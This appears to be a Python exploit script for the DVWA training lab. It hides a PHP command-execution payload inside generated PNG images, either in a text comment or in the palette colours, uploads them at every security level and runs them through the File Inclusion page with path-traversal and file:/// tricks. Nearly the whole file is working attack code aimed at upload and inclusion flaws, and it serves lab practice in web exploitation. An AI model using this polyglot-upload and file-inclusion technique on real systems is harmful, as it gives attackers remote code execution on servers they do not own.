# Hides PHP code in a picture, uploads it to DVWA and lets the File Inclusion page run it, at all four levels.
# python3 upload.py               prints a table. "ran" means that the answer had the output of my code in it
# python3 upload.py cat.png       only writes the picture that has the code in its colours
import http.client
import re
import struct
import sys
import zlib
from dvwa import HOST, LEVELS, Session

CODE = b"<?=exec('id')?>"                      # "id" prints the user. 15 letters, 3 for each colour, make five colours
CAT = """................
..1..........1..
..11........11..
..141......141..
..111111111111..
.11111111111111.
.11001111110011.
.11001111110011.
.11111111111111.
.31111122111113.
.11111122111111.
.31112111121113.
..111122221111..
...1111111111...
................
................"""


def chunk(kind, data):
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))


def picture(colours, note=b""):
    """A PNG of a cat, 192 pixels wide. Every pixel is the number of one of the five colours."""
    rows = [b"".join(bytes([int(c.replace(".", "4"))]) * 12 for c in line) for line in CAT.splitlines()]
    pixels = b"".join((b"\0" + row) * 12 for row in rows)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 192, 192, 8, 3, 0, 0, 0)) + chunk(b"PLTE", colours)
            + (chunk(b"tEXt", b"Comment\0" + note) if note else b"") + chunk(b"IDAT", zlib.compress(pixels)) + chunk(b"IEND", b""))


def cookies(me):
    return "; ".join(f"{name}={value}" for name, value in me.cookies.items())


def upload(me, name, data, kind):
    """Sends the upload form. Returns the name the file got, or None."""
    me.get("/vulnerabilities/upload/")                                     # the last level wants the token from this page
    body = b""
    for field, file, value in (("uploaded", name, data), ("Upload", None, b"Upload"), ("user_token", None, me.token.encode())):
        head = f'form-data; name="{field}"' + (f'; filename="{file}"\r\nContent-Type: {kind}' if file else "")
        body += f"--cut\r\nContent-Disposition: {head}\r\n\r\n".encode() + value + b"\r\n"
    link = http.client.HTTPConnection(HOST, timeout=30)
    link.request("POST", "/vulnerabilities/upload/", body + b"--cut--\r\n",
                 {"Content-Type": "multipart/form-data; boundary=cut", "Cookie": cookies(me)})
    found = re.search(r"([\w.]+)(?:</a>)? succesfully", link.getresponse().read().decode())
    return found and found[1]


def fetch(me, where):
    link = http.client.HTTPConnection(HOST, timeout=30)
    link.request("GET", where, headers={"Cookie": cookies(me)})
    return link.getresponse().read()


def ran(answer):
    found = re.search(rb"uid=\d+\(\S+\)", answer)
    return found and found[0].decode()


if __name__ == "__main__":
    if len(sys.argv) > 1:
        open(sys.argv[1], "wb").write(picture(CODE))
        sys.exit()
    plain = bytes([58, 64, 62, 100, 121, 102, 98, 41, 38, 106, 99, 40, 42, 62, 63])
    files = [("a program", "shell.php", CODE, "text/php"), ("a program sent as image/png", "shell2.php", CODE, "image/png"),
             ("a cat, code in a note", "note.png", picture(plain, CODE), "image/png"), ("a cat, code in its colours", "cat.png", picture(CODE), "image/png")]
    ways = {"opened": "/hackable/uploads/", "../": "/vulnerabilities/fi/?page=../../hackable/uploads/",
            "....//": "/vulnerabilities/fi/?page=....//....//hackable/uploads/", "file:///": "/vulnerabilities/fi/?page=file:///var/www/html/hackable/uploads/"}
    print(f"{'level':12}{'I upload':29}{'kept':7}" + "".join(f"{way:9}" for way in ways).rstrip())
    for level in LEVELS:
        me = Session(level)
        for what, name, data, kind in files:
            stored = upload(me, name, data, kind)
            if not stored:
                print(f"{level:12}{what:29}refused")
                continue
            back = fetch(me, ways["opened"] + stored)
            kept = "yes" if CODE in back or ran(back) else "no"                 # is my code still in the stored file?
            results = "".join(f"{'ran' if ran(fetch(me, where + stored)) else '-':9}" for where in ways.values())
            print(f"{level:12}{what:29}{kept:7}{results}".rstrip())
    answer = fetch(Session("high"), ways["file:///"] + stored)
    print(f"\nThe last file again, now included at the high level: {ran(answer)}")
